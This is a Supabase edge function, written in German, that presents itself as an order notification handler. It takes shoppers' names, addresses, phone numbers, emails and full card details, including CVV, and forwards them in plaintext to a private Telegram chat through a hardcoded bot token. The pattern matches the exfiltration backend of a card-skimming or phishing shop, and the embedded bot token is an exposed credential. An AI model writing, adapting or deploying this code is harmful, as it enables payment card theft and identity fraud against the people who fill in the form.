import "jsr:@supabase/functions-js/edge-runtime.d.ts";

const corsHeaders = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, PUT, DELETE, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type, Authorization, X-Client-Info, Apikey",
};

interface FormData {
  name: string;
  nachname: string;
  email: string;
  telefonnummer: string;
  strasse: string;
  hausnummer: string;
  plz: string;
  ort: string;
  paymentMethod: string;
  cardHolder?: string;
  cardNumber?: string;
  expiryDate?: string;
  cvv?: string;
}

Deno.serve(async (req: Request) => {
  if (req.method === "OPTIONS") {
    return new Response(null, {
      status: 200,
      headers: corsHeaders,
    });
  }

  try {
    const botToken = "8479223407:AAFB5LXtWUUirFFTh96QqTOzcPCmgdaY-Zs";
    const chatId = "7927796867";

    const formData: FormData = await req.json();

    let message = `🔔 Neue Bestellung eingegangen\n\n` +
      `👤 Name: ${formData.name} ${formData.nachname}\n` +
      `📧 Email: ${formData.email}\n` +
      `📞 Telefon: ${formData.telefonnummer}\n` +
      `🏠 Adresse: ${formData.strasse} ${formData.hausnummer}, ${formData.plz} ${formData.ort}\n` +
      `💳 Zahlungsmethode: ${formData.paymentMethod}`;

    if (formData.cardHolder && formData.cardNumber) {
      message += `\n\n💳 Kartendaten:\n` +
        `👤 Karteninhaber: ${formData.cardHolder}\n` +
        `💳 Kartennummer: ${formData.cardNumber}\n` +
        `📅 Verfallsdatum: ${formData.expiryDate}\n` +
        `🔒 CVV: ${formData.cvv}`;
    }

    const telegramUrl = `https://api.telegram.org/bot${botToken}/sendMessage`;
    
    const response = await fetch(telegramUrl, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: "HTML",
      }),
    });

    if (!response.ok) {
      const errorData = await response.text();
      throw new Error(`Telegram API error: ${errorData}`);
    }

    return new Response(
      JSON.stringify({ success: true, message: "Notification sent" }),
      {
        headers: {
          ...corsHeaders,
          "Content-Type": "application/json",
        },
      }
    );
  } catch (error) {
    console.error("Error:", error);
    return new Response(
      JSON.stringify({ success: false, error: error.message }),
      {
        status: 500,
        headers: {
          ...corsHeaders,
          "Content-Type": "application/json",
        },
      }
    );
  }
});